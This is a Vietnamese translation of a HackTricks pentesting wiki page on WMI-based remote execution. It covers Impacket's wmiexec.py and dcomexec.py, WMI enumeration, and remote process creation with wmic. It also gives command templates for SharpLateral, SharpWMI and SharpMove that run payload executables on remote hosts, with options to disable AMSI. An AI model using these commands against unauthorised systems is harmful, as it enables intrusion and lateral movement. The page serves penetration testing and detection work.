# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Giải thích cách hoạt động

Có thể mở các tiến trình trên những máy chủ mà ta biết tên người dùng và mật khẩu hoặc hash, bằng cách sử dụng WMI. Wmiexec thực thi các lệnh bằng WMI, mang lại trải nghiệm shell bán tương tác.

**dcomexec.py:** Bằng cách sử dụng các endpoint DCOM khác nhau, script này cung cấp một shell bán tương tác tương tự như `wmiexec.py`. Giá trị `-object` được chọn sẽ xác định endpoint; các đối tượng được hỗ trợ bao gồm `MMC20.Application`, `ShellWindows` và `ShellBrowserWindow`, trong đó đối tượng sau cung cấp kỹ thuật Shell Browser Window được nhấn mạnh trong hướng dẫn ban đầu.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Truy xuất đầu ra WMI của Impacket

`wmiexec.py` gọi `Win32_Process.Create` qua DCOM/WMI bằng tài khoản quản trị viên được cung cấp. Theo mặc định, công cụ chuyển hướng stdout và stderr vào một tệp tạm thời có tên bắt đầu bằng `__` theo sau là dấu thời gian, nằm trong share `ADMIN$` của mục tiêu, đọc tệp qua SMB rồi xóa tệp. Vì vậy, việc truy xuất đầu ra cần có quyền truy cập DCOM, cùng một share mà tiến trình từ xa có thể ghi vào và có thể đọc qua SMB. Tùy chọn `-share` chọn một share đầu ra khác; `-nooutput` thực thi lệnh mà không tạo kết nối SMB hoặc truy xuất đầu ra.<sup>[[4]](#references)</sup>

Do đó, một tệp `__` được phát hiện trong `ADMIN$` có thể là tạo tác tạm thời chứa kết quả lệnh, chứ không phải một tệp thực thi được đưa vào máy.<sup>[[4]](#references)[[5]](#references)</sup> Trường hợp được báo cáo đã sử dụng riêng [các giá trị Windows Registry để lưu tạm và trả kết quả](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) cho các lệnh chạy qua DCOM/CIM; đó không phải là đường dẫn đầu ra SMB mặc định của `wmiexec.py`.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Các kiến thức cơ bản về WMI

### <span class="translation-source-anchor" id="namespace"></span>Không gian tên

Được tổ chức theo cấu trúc phân cấp kiểu thư mục, vùng chứa cấp cao nhất của WMI là \root, bên dưới đó có các thư mục bổ sung, được gọi là không gian tên.<sup>[[1]](#references)</sup>
Lệnh liệt kê không gian tên:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Các lớp trong một không gian tên có thể được liệt kê bằng cách:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Các lớp**

Biết tên một lớp WMI, chẳng hạn như win32_process, và namespace mà lớp đó nằm trong là điều rất quan trọng đối với mọi thao tác WMI.
Các lệnh liệt kê những lớp bắt đầu bằng `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Gọi một lớp:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Phương thức

Các phương thức, là một hoặc nhiều hàm có thể thực thi của các lớp WMI, có thể được thực thi.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Liệt kê WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Trạng thái dịch vụ WMI

Các lệnh để xác minh dịch vụ WMI có đang hoạt động hay không:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Thông tin hệ thống và tiến trình

Thu thập thông tin hệ thống và tiến trình thông qua WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Đối với kẻ tấn công, WMI là một công cụ mạnh mẽ để liệt kê dữ liệu nhạy cảm về các hệ thống hoặc miền.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Truy vấn WMI từ xa để lấy thông tin cụ thể, chẳng hạn như quản trị viên cục bộ hoặc người dùng đã đăng nhập, có thể thực hiện được nếu xây dựng lệnh cẩn thận.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Truy vấn WMI từ xa thủ công**

Có thể xác định một cách kín đáo các quản trị viên cục bộ trên máy từ xa và người dùng đã đăng nhập thông qua các truy vấn WMI cụ thể. `wmic` cũng hỗ trợ đọc từ tệp văn bản để thực thi lệnh đồng thời trên nhiều nút.<sup>[[1]](#references)</sup>

Để thực thi từ xa một tiến trình thông qua WMI, chẳng hạn như triển khai một agent Empire, cấu trúc lệnh sau được sử dụng; việc thực thi thành công được biểu thị bằng giá trị trả về là "0":<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Quy trình này minh họa khả năng thực thi từ xa và liệt kê hệ thống của WMI, làm nổi bật tính hữu ích của nó đối với cả quản trị hệ thống lẫn kiểm thử xâm nhập.

## <span class="translation-source-anchor" id="automatic-tools"></span>Công cụ tự động

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Bạn cũng có thể sử dụng **`wmiexec` của Impacket**.


## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Dùng thông tin xác thực để chiếm quyền kiểm soát các máy Windows - Phần 3 (WMI và WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Hướng dẫn dành cho người mới bắt đầu về Bộ công cụ Impacket, Phần 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – Mã độc tống tiền 3AM tấn công các trường học châu Âu](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
